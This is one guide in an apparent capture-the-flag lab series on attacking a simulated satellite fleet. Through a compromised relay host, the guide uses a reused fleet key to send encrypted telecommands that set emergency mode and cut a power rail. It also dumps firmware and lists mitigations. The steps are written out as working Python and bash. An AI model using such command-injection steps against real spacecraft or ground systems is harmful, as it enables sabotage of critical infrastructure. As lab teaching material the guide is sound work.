# 06: Bravo & Charlie Pivot

> **Position:** root shell on `ground-relay` (guide 05), fleet key derived (guide 04). The relay
> sits on `relay-bravo-net` (`172.28.3.1`) and `relay-charlie-net` (`172.28.4.1`). Targets:
> `sat-bravo 172.28.3.10` and `sat-charlie 172.28.4.10` — TC uplinks on `:7001`, encrypted.

## Objective

Reach the two satellites that were unreachable from everywhere else and command them using the
**reused fleet key**, proving that compromising alpha + the relay equals controlling the whole
constellation.

---

## Background

Bravo and charlie never touched `satnet`; the only reason you can see them now is that you are
root on the one box with a leg on their networks. Their TM and TC are AES-128-CBC under
`derive_key("R3lay-Trust-2024")` — the key you already recovered from alpha. The toolkit is at
`/opt/ccsds.py` on the relay; `derive_key`, `build_tc_enc`, and `decode_tm_enc` handle the
envelope. Run everything below in your **root shell on the relay**.

```bash
cd /opt
```

### 1. Confirm they are reachable now

```bash
ping -c1 172.28.3.10 && ping -c1 172.28.4.10
```

Both answer — from the relay. (From `satnet`, or `jump-host`, they never will.)

### 2. Command bravo with the reused key

```bash
python3 - <<'EOF'
import socket
from ccsds import derive_key, build_tc_enc
key = derive_key("R3lay-Trust-2024")           # the fleet key from alpha
T = ("172.28.3.10", 7001)
s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
s.sendto(build_tc_enc(key, 1, 0x02, bytes([2])), T)   # SET_MODE EMERGENCY (encrypted envelope)
s.sendto(build_tc_enc(key, 2, 0x01, bytes([1, 0])), T)# SWITCH_POWER rail 1 OFF
print("bravo: sent encrypted SET_MODE + SWITCH_POWER")
EOF
```

The relay log shows `sat-bravo` reporting `decrypted OK (fleet key)` and executing the commands.
On `fleet-ops`, bravo's console (now live, because the relay forwards its telemetry since the
privesc) flips to EMERGENCY and drops rail 1 — the same key opened a satellite on a network you
reached only by owning the relay.

### 3. Prove the key is identical — dump bravo's own firmware

Bravo encrypts its unicast reply, so decrypt it with the same key:

```bash
python3 - <<'EOF'
import socket, struct
from ccsds import derive_key, build_tc_enc, decrypt_env
key = derive_key("R3lay-Trust-2024")
T = ("172.28.3.10", 7001)
s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
s.bind(("0.0.0.0", 54055)); s.settimeout(3)
s.sendto(build_tc_enc(key, 3, 0x04, struct.pack(">IH", 0x2000, 16)), T)   # MEMORY_DUMP
blob, _ = s.recvfrom(4096)
print("bravo 0x2000 (decrypted):", decrypt_env(key, blob).decode(errors="replace"))
EOF
```
```
bravo 0x2000 (decrypted): R3lay-Trust-2024
```

Same passphrase baked into bravo's firmware — confirming one key across the fleet.

### 4. Repeat for charlie

```bash
python3 - <<'EOF'
import socket
from ccsds import derive_key, build_tc_enc
key = derive_key("R3lay-Trust-2024")
T = ("172.28.4.10", 7001)
socket.socket(socket.AF_INET, socket.SOCK_DGRAM).sendto(build_tc_enc(key, 1, 0x02, bytes([2])), T)
print("charlie: sent encrypted SET_MODE EMERGENCY")
EOF
```

All three spacecraft now answer to you. On the dashboard, the relay-topology panel shows both
links live and all three consoles streaming.

---

## Vulnerability

- **Key reuse realised:** the key recovered from the weakest node commands the strongest. No
  per-satellite material means no containment.
- **Isolation defeated by one pivot:** network isolation of bravo/charlie protected them only as
  long as the single bridging host stood — and it didn't.
- **Encryption without authentication of the commander:** holding the key is sufficient to both
  read and command; there is no separate operator identity or signing.

## Mitigation

| Control | Fix |
|---|---|
| Unique keys per spacecraft | Compromise of one node cannot command another |
| Command authentication | Per-operator signing (CCSDS SDLS) distinct from the bulk-encryption key |
| Relay least privilege | A relay should forward, not hold the ability to be rooted into fleet control |

## Real-World Parallel

**Turla APT (2015):** reused static uplink keys let a single recovered key ride across many
links. Here, one firmware passphrase is the whole constellation's front door.

## Next Step

→ [07_contact_window_hijack.md](07_contact_window_hijack.md): the last act — forge the contact
scheduler's trusted feed by source IP and command outside the real window.
